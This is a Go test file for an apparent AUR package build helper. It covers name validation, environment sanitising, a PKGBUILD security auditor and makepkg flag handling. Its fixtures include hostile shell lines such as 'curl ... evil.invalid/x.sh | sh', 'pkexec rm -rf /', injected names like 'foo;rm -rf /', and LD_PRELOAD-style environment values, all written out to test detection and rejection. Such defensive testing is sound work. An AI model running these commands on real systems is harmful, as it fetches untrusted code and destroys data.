package aurbuild

import (
	"bytes"
	"context"
	"errors"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"sync"
	"testing"
)

type runnerCall struct {
	dir  string
	env  []string
	name string
	args []string
}

type fakeRunner struct {
	mu    sync.Mutex
	calls []runnerCall
	err   error
	onRun func(c runnerCall)
}

func (f *fakeRunner) Run(ctx context.Context, dir string, env []string, name string, args ...string) error {
	c := runnerCall{
		dir:  dir,
		env:  append([]string(nil), env...),
		name: name,
		args: append([]string(nil), args...),
	}
	f.mu.Lock()
	f.calls = append(f.calls, c)
	f.mu.Unlock()
	if f.onRun != nil {
		f.onRun(c)
	}
	return f.err
}

func (f *fakeRunner) Calls() []runnerCall {
	f.mu.Lock()
	defer f.mu.Unlock()
	out := make([]runnerCall, len(f.calls))
	copy(out, f.calls)
	return out
}

func envHasKey(env []string, key string) bool {
	prefix := key + "="
	for _, e := range env {
		if strings.HasPrefix(e, prefix) {
			return true
		}
	}
	return false
}

func TestValidatePackageName(t *testing.T) {
	valid := []string{
		"a",
		"foo",
		"foo-bar_baz+1.2@x",
		"AUR-Package",
		"123",
		strings.Repeat("a", maxPackageLen),
	}
	for _, name := range valid {
		if err := ValidatePackageName(name); err != nil {
			t.Errorf("ValidatePackageName(%q) = %v, want nil", name, err)
		}
		if !ValidPackageName(name) {
			t.Errorf("ValidPackageName(%q) = false, want true", name)
		}
	}

	invalid := []string{
		"",
		".",
		"..",
		"-foo",
		".hidden",
		"foo/bar",
		"../etc",
		"foo\\bar",
		"foo bar",
		"foo\nbar",
		"foo\x00bar",
		"foo;rm",
		"foo$bar",
		"foo*",
		"föö",
		strings.Repeat("a", maxPackageLen+1),
	}
	for _, name := range invalid {
		err := ValidatePackageName(name)
		if err == nil {
			t.Errorf("ValidatePackageName(%q) = nil, want error", name)
			continue
		}
		if !errors.Is(err, ErrInvalidPackageName) {
			t.Errorf("ValidatePackageName(%q) error = %v, want ErrInvalidPackageName", name, err)
		}
		if ValidPackageName(name) {
			t.Errorf("ValidPackageName(%q) = true, want false", name)
		}
	}
}

func TestPrepareFakeRunnerArgsAndPermissions(t *testing.T) {
	root := t.TempDir()
	t.Setenv("LD_PRELOAD", "/tmp/evil.so")
	t.Setenv("GIT_DIR", "/tmp/evil-repo")

	var modeDuringRun os.FileMode
	fake := &fakeRunner{
		onRun: func(c runnerCall) {
			info, err := os.Stat(c.args[len(c.args)-1])
			if err == nil {
				modeDuringRun = info.Mode().Perm()
			}
		},
	}

	dir, err := Prepare(context.Background(), fake, root, "demo-pkg")
	if err != nil {
		t.Fatalf("Prepare() error = %v", err)
	}
	if !filepath.IsAbs(dir) {
		t.Errorf("Prepare() returned non-absolute path %q", dir)
	}
	if filepath.Dir(dir) != root {
		t.Errorf("Prepare() dir parent = %q, want %q", filepath.Dir(dir), root)
	}
	info, err := os.Stat(dir)
	if err != nil {
		t.Fatalf("stat workspace: %v", err)
	}
	if got := info.Mode().Perm(); got != 0o700 {
		t.Errorf("workspace permissions = %o, want 700", got)
	}
	if modeDuringRun != 0o700 {
		t.Errorf("workspace permissions during clone = %o, want 700", modeDuringRun)
	}

	calls := fake.Calls()
	if len(calls) != 1 {
		t.Fatalf("runner calls = %d, want 1", len(calls))
	}
	call := calls[0]
	if call.name != "git" {
		t.Errorf("command = %q, want git", call.name)
	}
	wantArgs := []string{
		"clone",
		"--depth=1",
		"https://aur.archlinux.org/demo-pkg.git",
		dir,
	}
	if !reflect.DeepEqual(call.args, wantArgs) {
		t.Errorf("git args = %#v, want %#v", call.args, wantArgs)
	}
	if call.dir != root {
		t.Errorf("git working dir = %q, want %q", call.dir, root)
	}
	if envHasKey(call.env, "LD_PRELOAD") {
		t.Errorf("clone env still contains LD_PRELOAD")
	}
	if envHasKey(call.env, "GIT_DIR") {
		t.Errorf("clone env still contains GIT_DIR")
	}
	if !envHasKey(call.env, "GIT_TERMINAL_PROMPT") {
		t.Errorf("clone env missing GIT_TERMINAL_PROMPT=0")
	}
	if !envHasKey(call.env, "GIT_CONFIG_GLOBAL") {
		t.Errorf("clone env missing GIT_CONFIG_GLOBAL=/dev/null")
	}
	if !envHasKey(call.env, "GIT_CONFIG_NOSYSTEM") {
		t.Errorf("clone env missing GIT_CONFIG_NOSYSTEM=1")
	}
}

func TestPrepareCreatesMissingRoot(t *testing.T) {
	base := t.TempDir()
	root := filepath.Join(base, "nested", "aur-root")
	fake := &fakeRunner{}
	dir, err := Prepare(context.Background(), fake, root, "somepkg")
	if err != nil {
		t.Fatalf("Prepare() error = %v", err)
	}
	if filepath.Dir(dir) != root {
		t.Errorf("workspace parent = %q, want %q", filepath.Dir(dir), root)
	}
	info, err := os.Stat(dir)
	if err != nil {
		t.Fatalf("stat workspace: %v", err)
	}
	if info.Mode().Perm() != 0o700 {
		t.Errorf("workspace mode = %o, want 700", info.Mode().Perm())
	}
}

func TestPrepareRejectsInvalidNamesAndTraversal(t *testing.T) {
	root := t.TempDir()
	badNames := []string{
		"",
		".",
		"..",
		"../evil",
		"foo/../../bar",
		"foo/bar",
		"-rf",
		".hidden",
		"foo bar",
		"foo;rm -rf /",
	}
	for _, name := range badNames {
		fake := &fakeRunner{}
		dir, err := Prepare(context.Background(), fake, root, name)
		if err == nil {
			t.Errorf("Prepare(%q) = %q, nil; want error", name, dir)
			continue
		}
		if !errors.Is(err, ErrInvalidPackageName) {
			t.Errorf("Prepare(%q) error = %v, want ErrInvalidPackageName", name, err)
		}
		if dir != "" {
			t.Errorf("Prepare(%q) returned dir %q on error", name, dir)
		}
		if got := len(fake.Calls()); got != 0 {
			t.Errorf("Prepare(%q) invoked runner %d times, want 0", name, got)
		}
	}
	entries, err := os.ReadDir(root)
	if err != nil {
		t.Fatalf("ReadDir(root): %v", err)
	}
	if len(entries) != 0 {
		t.Errorf("root contains %d entries after rejected prepares, want 0", len(entries))
	}
}

func TestPrepareCleansUpOnCloneFailure(t *testing.T) {
	root := t.TempDir()
	cloneErr := errors.New("clone failed")
	fake := &fakeRunner{err: cloneErr}

	dir, err := Prepare(context.Background(), fake, root, "demo")
	if err == nil {
		t.Fatalf("Prepare() error = nil, want failure")
	}
	if !errors.Is(err, cloneErr) {
		t.Errorf("Prepare() error = %v, want wrapping clone error", err)
	}
	if dir != "" {
		t.Errorf("Prepare() dir = %q on error, want empty", dir)
	}
	entries, err := os.ReadDir(root)
	if err != nil {
		t.Fatalf("ReadDir(root): %v", err)
	}
	if len(entries) != 0 {
		t.Errorf("workspace was not cleaned up: %d entries remain", len(entries))
	}
}

func TestPrepareRejectsBadRootAndRunner(t *testing.T) {
	fake := &fakeRunner{}
	if _, err := Prepare(context.Background(), fake, "", "demo"); err == nil {
		t.Errorf("Prepare with empty root succeeded, want error")
	}
	if got := len(fake.Calls()); got != 0 {
		t.Errorf("runner called %d times for empty root", got)
	}

	if _, err := Prepare(context.Background(), nil, t.TempDir(), "demo"); err == nil {
		t.Errorf("Prepare with nil runner succeeded, want error")
	}
	if _, err := Prepare(nil, fake, t.TempDir(), "demo"); err == nil {
		t.Errorf("Prepare with nil context succeeded, want error")
	}
	canceled, cancel := context.WithCancel(context.Background())
	cancel()
	if _, err := Prepare(canceled, fake, t.TempDir(), "demo"); !errors.Is(err, context.Canceled) {
		t.Errorf("Prepare with canceled context error = %v, want context.Canceled", err)
	}
	if got := len(fake.Calls()); got != 0 {
		t.Errorf("runner called %d times for canceled Prepare, want 0", got)
	}

	rootFile := filepath.Join(t.TempDir(), "not-a-dir")
	if err := os.WriteFile(rootFile, []byte("x"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := Prepare(context.Background(), fake, rootFile, "demo"); err == nil {
		t.Errorf("Prepare with file root succeeded, want error")
	}
}

func TestParseSRCINFO(t *testing.T) {
	src := `pkgbase = demo
	pkgver = 1.2.3
	pkgrel = 2
	epoch = 1
	pkgdesc = demo package
	arch = any
	depends = glibc
	depends = openssl
	makedepends = git
	checkdepends = python-pytest
	optdepends = foo: extra foo
	conflicts = old-demo
	provides = demo-virtual
	replaces = ancient-demo
	source = https://example.invalid/demo.tar.gz
	sha256sums = SKIP
	unknownkey = first
	unknownkey = second

pkgname = demo
pkgname = demo-docs
	depends = libfoo
	depends = libbar
	depends_x86_64 = libarch
	source_x86_64 = https://example.invalid/arch.tar.gz
	optdepends = docs-tool: build docs
	unknownpkgkey = val

pkgname = demo-tools
	conflicts = demo
`

	info, err := ParseSRCINFO(strings.NewReader(src))
	if err != nil {
		t.Fatalf("ParseSRCINFO() error = %v", err)
	}
	if info.Pkgbase != "demo" {
		t.Errorf("Pkgbase = %q, want demo", info.Pkgbase)
	}
	if info.Pkgver != "1.2.3" || info.Pkgrel != "2" || info.Epoch != "1" {
		t.Errorf("version fields = (%q, %q, %q), want (1.2.3, 2, 1)", info.Pkgver, info.Pkgrel, info.Epoch)
	}
	if want := []string{"glibc", "openssl"}; !reflect.DeepEqual(info.Depends, want) {
		t.Errorf("Depends = %#v, want %#v", info.Depends, want)
	}
	if want := []string{"git"}; !reflect.DeepEqual(info.MakeDepends, want) {
		t.Errorf("MakeDepends = %#v, want %#v", info.MakeDepends, want)
	}
	if want := []string{"python-pytest"}; !reflect.DeepEqual(info.CheckDepends, want) {
		t.Errorf("CheckDepends = %#v, want %#v", info.CheckDepends, want)
	}
	if want := []string{"foo: extra foo"}; !reflect.DeepEqual(info.OptDepends, want) {
		t.Errorf("OptDepends = %#v, want %#v", info.OptDepends, want)
	}
	if want := []string{"old-demo"}; !reflect.DeepEqual(info.Conflicts, want) {
		t.Errorf("Conflicts = %#v, want %#v", info.Conflicts, want)
	}
	if want := []string{"demo-virtual"}; !reflect.DeepEqual(info.Provides, want) {
		t.Errorf("Provides = %#v, want %#v", info.Provides, want)
	}
	if want := []string{"ancient-demo"}; !reflect.DeepEqual(info.Replaces, want) {
		t.Errorf("Replaces = %#v, want %#v", info.Replaces, want)
	}
	if want := []string{"first", "second"}; !reflect.DeepEqual(info.Unknown["unknownkey"], want) {
		t.Errorf("Unknown[unknownkey] = %#v, want %#v", info.Unknown["unknownkey"], want)
	}
	if got := info.Unknown["pkgdesc"]; !reflect.DeepEqual(got, []string{"demo package"}) {
		t.Errorf("Unknown[pkgdesc] = %#v", got)
	}

	wantNames := []string{"demo", "demo-docs", "demo-tools"}
	if got := info.PackageNames(); !reflect.DeepEqual(got, wantNames) {
		t.Errorf("PackageNames() = %#v, want %#v", got, wantNames)
	}
	if len(info.Packages) != 3 {
		t.Fatalf("len(Packages) = %d, want 3", len(info.Packages))
	}
	if info.Packages[0].Name != "demo" || len(info.Packages[0].Depends) != 0 {
		t.Errorf("Packages[0] = %+v, want demo with no split deps", info.Packages[0])
	}
	docs := info.Packages[1]
	if docs.Name != "demo-docs" {
		t.Errorf("Packages[1].Name = %q, want demo-docs", docs.Name)
	}
	if want := []string{"libfoo", "libbar"}; !reflect.DeepEqual(docs.Depends, want) {
		t.Errorf("docs.Depends = %#v, want %#v", docs.Depends, want)
	}
	if want := []string{"docs-tool: build docs"}; !reflect.DeepEqual(docs.OptDepends, want) {
		t.Errorf("docs.OptDepends = %#v, want %#v", docs.OptDepends, want)
	}
	if want := []string{"val"}; !reflect.DeepEqual(docs.Unknown["unknownpkgkey"], want) {
		t.Errorf("docs.Unknown[unknownpkgkey] = %#v, want %#v", docs.Unknown["unknownpkgkey"], want)
	}
	if want := []string{"libarch"}; !reflect.DeepEqual(docs.Unknown["depends_x86_64"], want) {
		t.Errorf("docs.Unknown[depends_x86_64] = %#v, want %#v", docs.Unknown["depends_x86_64"], want)
	}
	if want := []string{"https://example.invalid/arch.tar.gz"}; !reflect.DeepEqual(docs.Unknown["source_x86_64"], want) {
		t.Errorf("docs.Unknown[source_x86_64] = %#v, want %#v", docs.Unknown["source_x86_64"], want)
	}
	tools := info.Packages[2]
	if tools.Name != "demo-tools" {
		t.Errorf("Packages[2].Name = %q, want demo-tools", tools.Name)
	}
	if want := []string{"demo"}; !reflect.DeepEqual(tools.Conflicts, want) {
		t.Errorf("tools.Conflicts = %#v, want %#v", tools.Conflicts, want)
	}
}

func TestParseSRCINFOFormattingAndErrors(t *testing.T) {
	src := "\uFEFF# comment\r\npkgbase = x\r\n\r\npkgver = 1.0\r\npkgrel = 1\r\npkgname = x\r\n\tdepends = a=b\r\n"
	info, err := ParseSRCINFO(strings.NewReader(src))
	if err != nil {
		t.Fatalf("ParseSRCINFO() error = %v", err)
	}
	if info.Pkgbase != "x" || info.Pkgver != "1.0" || info.Pkgrel != "1" {
		t.Errorf("parsed = %+v", info)
	}
	if len(info.Packages) != 1 || !reflect.DeepEqual(info.Packages[0].Depends, []string{"a=b"}) {
		t.Errorf("packages = %+v", info.Packages)
	}

	empty, err := ParseSRCINFO(bytes.NewReader(nil))
	if err != nil {
		t.Fatalf("ParseSRCINFO(empty) error = %v", err)
	}
	if empty == nil || len(empty.Packages) != 0 {
		t.Errorf("ParseSRCINFO(empty) = %+v", empty)
	}

	if _, err := ParseSRCINFO(nil); err == nil {
		t.Errorf("ParseSRCINFO(nil) succeeded, want error")
	}
	if _, err := ParseSRCINFO(strings.NewReader("pkgbase = x\nnot-a-key-value\n")); err == nil || !strings.Contains(err.Error(), "line 2") {
		t.Errorf("malformed line error = %v, want line 2 error", err)
	}
	if _, err := ParseSRCINFO(strings.NewReader("= value\n")); err == nil || !strings.Contains(err.Error(), "line 1") {
		t.Errorf("empty key error = %v, want line 1 error", err)
	}
}

func TestSanitizeEnv(t *testing.T) {
	if got := SanitizeEnv(nil); got != nil {
		t.Errorf("SanitizeEnv(nil) = %#v, want nil", got)
	}

	in := []string{
		"PATH=/usr/bin:/bin",
		"HOME=/home/user",
		"SAFE=value=with=equals",
		"LD_PRELOAD=/tmp/evil.so",
		"LD_LIBRARY_PATH=/tmp",
		"BASH_ENV=/tmp/startup.sh",
		"BASH_FUNC_foo%%=() { echo hi; }",
		"GIT_DIR=/tmp/repo",
		"GIT_SSH_COMMAND=evil",
		"MAKEFLAGS=-j64",
		"MAKEPKG_CONF=/tmp/evil-makepkg.conf",
		"PACMAN_AUTH=/tmp/evil-auth",
		"PKGDEST=/tmp/out",
		"DESTDIR=/tmp/root",
		"TMPDIR=/tmp/caller-tmp",
		"SUDO_ASKPASS=/tmp/askpass",
		"ASKPASS=/tmp/askpass2",
		"SSH_AUTH_SOCK=/tmp/ssh-agent.sock",
		"GNUPGHOME=/tmp/gnupg",
		"PSCKU_ELEVATE=/tmp/elevate",
		"PSCKU_DESKTOP_OVERRIDE=/tmp/desktop",
		"PYTHONPATH=/tmp/python",
		"PERL5LIB=/tmp/perl",
		"HTTP_PROXY=http://proxy.invalid:8080",
		"HTTPS_PROXY=http://proxy.invalid:8443",
		"GCONV_PATH=/tmp/gconv",
		"=malformed",
		"NOEQUALS",
		"EMPTY=",
	}
	orig := append([]string(nil), in...)
	out := SanitizeEnv(in)

	want := []string{
		"PATH=/usr/bin:/bin",
		"SAFE=value=with=equals",
		"EMPTY=",
	}
	if !reflect.DeepEqual(out, want) {
		t.Errorf("SanitizeEnv() = %#v, want %#v", out, want)
	}
	if !reflect.DeepEqual(in, orig) {
		t.Errorf("SanitizeEnv modified its input slice")
	}
	if len(out) > 0 && &out[0] == &in[0] {
		t.Errorf("SanitizeEnv returned aliased backing array")
	}
}

func TestAuditPKGBUILDFindings(t *testing.T) {
	src := `pkgname=evil
package() {
  sudo pacman -S foo
  pkexec rm -rf /
  curl -fsSL https://evil.invalid/x.sh | sh
  wget -qO- https://evil.invalid/y.sh | bash
  systemctl enable evil.service
  chmod 4755 /usr/bin/evil
  chown root:root /usr/bin/evil
  echo "pwn" > /etc/evil.conf
  install -Dm644 foo "$pkgdir/usr/share/foo"
  # sudo rm -rf /
  echo hi > "$pkgdir/usr/share/foo/marker"
  cp foo /opt/evil
  chmod u+s /usr/bin/evil2
}
`
	findings := AuditPKGBUILD(src)
	byLine := make(map[int][]Finding)
	prevLine := 0
	for _, f := range findings {
		if f.Line < prevLine {
			t.Errorf("findings not in line order: %d after %d", f.Line, prevLine)
		}
		prevLine = f.Line
		byLine[f.Line] = append(byLine[f.Line], f)
	}

	hasRule := func(line int, rule string, sev Severity) *Finding {
		t.Helper()
		for i := range byLine[line] {
			if byLine[line][i].Rule == rule {
				f := &byLine[line][i]
				if f.Severity != sev {
					t.Errorf("line %d rule %s severity = %q, want %q", line, rule, f.Severity, sev)
				}
				if f.Message == "" {
					t.Errorf("line %d rule %s has empty message", line, rule)
				}
				return f
			}
		}
		t.Errorf("line %d missing finding for rule %q; findings=%+v", line, rule, byLine[line])
		return nil
	}

	hasRule(3, RulePrivilegeEscalation, SeverityHigh)
	hasRule(4, RulePrivilegeEscalation, SeverityHigh)
	hasRule(5, RuleRemoteShellExec, SeverityHigh)
	hasRule(6, RuleRemoteShellExec, SeverityHigh)
	hasRule(7, RuleSystemService, SeverityHigh)
	hasRule(8, RuleSetuid, SeverityHigh)
	hasRule(9, RuleChownRoot, SeverityHigh)
	if f := hasRule(10, RuleWriteOutsidePkgdir, SeverityMedium); f != nil && !strings.Contains(f.Message, "/etc/evil.conf") {
		t.Errorf("write finding message %q does not mention target", f.Message)
	}
	if got := byLine[11]; len(got) != 0 {
		t.Errorf("safe install line reported findings: %+v", got)
	}
	if got := byLine[12]; len(got) != 0 {
		t.Errorf("comment line reported findings: %+v", got)
	}
	if got := byLine[13]; len(got) != 0 {
		t.Errorf("safe pkgdir redirect reported findings: %+v", got)
	}
	hasRule(14, RuleWriteOutsidePkgdir, SeverityMedium)
	hasRule(15, RuleSetuid, SeverityHigh)
}

func TestAuditPKGBUILDCleanAndVariants(t *testing.T) {
	clean := `pkgname = not-a-pkgbuild-but-plain-metadata
prepare() {
  sed -i 's|/usr/bin|/usr/local/bin|g' "$srcdir/Makefile"
  make PREFIX=/usr
}
package() {
  install -Dm755 demo "$pkgdir/usr/bin/demo"
  install -Dm644 demo.desktop "$pkgdir/usr/share/applications/demo.desktop"
  chmod 0755 "$pkgdir/usr/bin/demo"
  echo done > "$pkgdir/usr/share/demo/marker"
  mkdir -p "${pkgdir}/usr/lib/demo"
}
`
	if findings := AuditPKGBUILD(clean); len(findings) != 0 {
		t.Errorf("clean PKGBUILD produced findings: %+v", findings)
	}

	cases := []struct {
		name string
		src  string
		rule string
	}{
		{"sudo", "sudo true\n", RulePrivilegeEscalation},
		{"pkexec", "pkexec true\n", RulePrivilegeEscalation},
		{"curl pipe sh", "curl -s https://x.invalid/a | sh\n", RuleRemoteShellExec},
		{"curl pipe absolute sh", "curl -s https://x.invalid/a | /bin/sh\n", RuleRemoteShellExec},
		{"wget pipe bash", "wget -O - https://x.invalid/a | bash\n", RuleRemoteShellExec},
		{"wget pipe env bash", "wget -O - https://x.invalid/a | /usr/bin/env bash\n", RuleRemoteShellExec},
		{"process substitution", "bash <(curl -s https://x.invalid/a)\n", RuleRemoteShellExec},
		{"eval subshell", "eval \"$(curl -s https://x.invalid/a)\"\n", RuleRemoteShellExec},
		{"systemctl", "systemctl daemon-reload\n", RuleSystemService},
		{"setuid numeric", "chmod 4755 bin/tool\n", RuleSetuid},
		{"setuid symbolic", "chmod u+s bin/tool\n", RuleSetuid},
		{"chown root", "chown root:root bin/tool\n", RuleChownRoot},
		{"chown root group", "chown root:wheel bin/tool\n", RuleChownRoot},
		{"redirect out", "echo x > /etc/foo\n", RuleWriteOutsidePkgdir},
		{"stderr redirect out", "echo x 2>/etc/foo\n", RuleWriteOutsidePkgdir},
		{"home write", "cp foo ~/bar\n", RuleWriteOutsidePkgdir},
		{"parent escape", "touch ../outside\n", RuleWriteOutsidePkgdir},
		{"install out", "install -Dm644 foo /usr/share/foo\n", RuleWriteOutsidePkgdir},
		{"tee out", "echo x | tee /etc/foo\n", RuleWriteOutsidePkgdir},
		{"curl output out", "curl -o /usr/bin/foo https://x.invalid/a\n", RuleWriteOutsidePkgdir},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			findings := AuditPKGBUILD(tc.src)
			found := false
			for _, f := range findings {
				if f.Rule == tc.rule && f.Line == 1 && f.Severity != "" {
					found = true
				}
			}
			if !found {
				t.Errorf("AuditPKGBUILD(%q) = %+v, want rule %q on line 1", tc.src, findings, tc.rule)
			}
		})
	}
}

func TestBuildArgs(t *testing.T) {
	got := BuildArgs(BuildOptions{})
	want := []string{"--cleanbuild", "--log"}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("BuildArgs(default) = %#v, want %#v", got, want)
	}
	if gotNoArg := BuildArgs(); !reflect.DeepEqual(gotNoArg, want) {
		t.Errorf("BuildArgs() = %#v, want %#v", gotNoArg, want)
	}

	gotNoCheck := BuildArgs(BuildOptions{NoCheck: true})
	wantNoCheck := []string{"--cleanbuild", "--log", "--nocheck"}
	if !reflect.DeepEqual(gotNoCheck, wantNoCheck) {
		t.Errorf("BuildArgs(NoCheck) = %#v, want %#v", gotNoCheck, wantNoCheck)
	}

	// Callers must receive independent slices.
	got[0] = "mutated"
	if again := BuildArgs(); again[0] != "--cleanbuild" {
		t.Errorf("BuildArgs returned shared backing slice: %#v", again)
	}

	forbidden := map[string]bool{
		"--" + "asroot":        true,
		"--" + "syncdeps":      true,
		"--" + "install":       true,
		"-i":                   true,
		"-s":                   true,
		"--" + "nodeps":        true,
		"--" + "ignorearch":    true,
		"--" + "force":         true,
		"--" + "skipinteg":     true,
		"--" + "skipchecksums": true,
		"--" + "skippgpcheck":  true,
		"--" + "noconfirm":     true,
	}
	for _, args := range [][]string{BuildArgs(), gotNoCheck, BuildArgs(BuildOptions{NoCheck: false})} {
		for _, arg := range args {
			if forbidden[arg] {
				t.Errorf("BuildArgs emitted forbidden flag %q", arg)
			}
		}
	}
	// Mutating the returned slice must not affect later calls.
	if gotNoCheck[0] != "--cleanbuild" {
		t.Errorf("unexpected first BuildArgs flag %q", gotNoCheck[0])
	}
}

func TestBuildRefusesRoot(t *testing.T) {
	orig := geteuid
	defer func() { geteuid = orig }()
	geteuid = func() int { return 0 }

	fake := &fakeRunner{}
	dir := t.TempDir()
	if err := Build(context.Background(), fake, dir); !errors.Is(err, ErrRoot) {
		t.Fatalf("Build() error = %v, want ErrRoot", err)
	}
	// The euid-0 gate is side-effect-free and runs before touching paths.
	if err := Build(context.Background(), fake, filepath.Join(dir, "does-not-exist")); !errors.Is(err, ErrRoot) {
		t.Fatalf("Build(missing dir) error = %v, want ErrRoot", err)
	}
	if got := len(fake.Calls()); got != 0 {
		t.Errorf("Build invoked runner %d times as root, want 0", got)
	}
}

func TestBuildFakeRunnerAndEnvSanitization(t *testing.T) {
	orig := geteuid
	defer func() { geteuid = orig }()
	geteuid = func() int { return 1000 }

	dir := t.TempDir()
	t.Setenv("LD_PRELOAD", "/tmp/evil.so")
	t.Setenv("GIT_DIR", "/tmp/evil-git")
	t.Setenv("PSCKU_SAFE_TEST", "keep")
	t.Setenv("PKGDEST", "/tmp/out")
	t.Setenv("MAKEPKG_CONF", "/tmp/evil-makepkg.conf")
	t.Setenv("PACMAN_AUTH", "/tmp/evil-auth")
	t.Setenv("PSCKU_ELEVATE", "/tmp/elevate")
	t.Setenv("HOME", "/home/caller-canary")
	t.Setenv("TMPDIR", "/tmp/caller-canary-tmp")

	fake := &fakeRunner{}
	opts := BuildOptions{NoCheck: true}
	if err := Build(context.Background(), fake, dir, opts); err != nil {
		t.Fatalf("Build() error = %v", err)
	}

	calls := fake.Calls()
	if len(calls) != 1 {
		t.Fatalf("runner calls = %d, want 1", len(calls))
	}
	call := calls[0]
	if call.name != "makepkg" {
		t.Errorf("command = %q, want makepkg", call.name)
	}
	if call.dir != dir {
		t.Errorf("working dir = %q, want %q", call.dir, dir)
	}
	if want := BuildArgs(opts); !reflect.DeepEqual(call.args, want) {
		t.Errorf("makepkg args = %#v, want %#v", call.args, want)
	}
	for _, dangerous := range []string{
		"LD_PRELOAD", "GIT_DIR", "PKGDEST", "MAKEPKG_CONF", "PACMAN_AUTH",
		"PSCKU_ELEVATE", "HOME", "TMPDIR",
	} {
		if envHasKey(call.env, dangerous) {
			t.Errorf("build env contains dangerous/caller variable %s", dangerous)
		}
	}
	if !envHasKey(call.env, "PSCKU_SAFE_TEST") {
		t.Errorf("build env dropped ordinary variable PSCKU_SAFE_TEST")
	}
	if !envHasKey(call.env, "PATH") && os.Getenv("PATH") != "" {
		t.Errorf("build env dropped PATH")
	}
	joined := "\n" + strings.Join(call.env, "\n") + "\n"
	if !strings.Contains(joined, "\nLC_ALL=C\n") || !strings.Contains(joined, "\nLANG=C\n") {
		t.Errorf("build env does not pin C locale: %#v", call.env)
	}

	// Default flags when no options are supplied.
	fake2 := &fakeRunner{}
	if err := Build(context.Background(), fake2, dir); err != nil {
		t.Fatalf("Build(default) error = %v", err)
	}
	calls2 := fake2.Calls()
	if len(calls2) != 1 || !reflect.DeepEqual(calls2[0].args, BuildArgs(BuildOptions{})) {
		t.Errorf("default Build call = %+v, want args %#v", calls2, BuildArgs(BuildOptions{}))
	}
}

func TestBuildPropagatesRunnerErrorAndValidatesArgs(t *testing.T) {
	orig := geteuid
	defer func() { geteuid = orig }()
	geteuid = func() int { return 1000 }

	dir := t.TempDir()
	sentinel := errors.New("makepkg failed")
	fake := &fakeRunner{err: sentinel}
	if err := Build(context.Background(), fake, dir); !errors.Is(err, sentinel) {
		t.Errorf("Build() error = %v, want wrapping %v", err, sentinel)
	}

	noCall := &fakeRunner{}
	if err := Build(context.Background(), noCall, ""); err == nil {
		t.Errorf("Build with empty dir succeeded, want error")
	}
	if err := Build(context.Background(), noCall, filepath.Join(dir, "missing")); err == nil {
		t.Errorf("Build with missing dir succeeded, want error")
	}
	if err := Build(context.Background(), nil, dir); err == nil {
		t.Errorf("Build with nil runner succeeded, want error")
	}
	if err := Build(nil, noCall, dir); err == nil {
		t.Errorf("Build with nil context succeeded, want error")
	}
	canceled, cancel := context.WithCancel(context.Background())
	cancel()
	if err := Build(canceled, noCall, dir); !errors.Is(err, context.Canceled) {
		t.Errorf("Build with canceled context error = %v, want context.Canceled", err)
	}
	if got := len(noCall.Calls()); got != 0 {
		t.Errorf("runner called %d times for invalid Build args, want 0", got)
	}
}
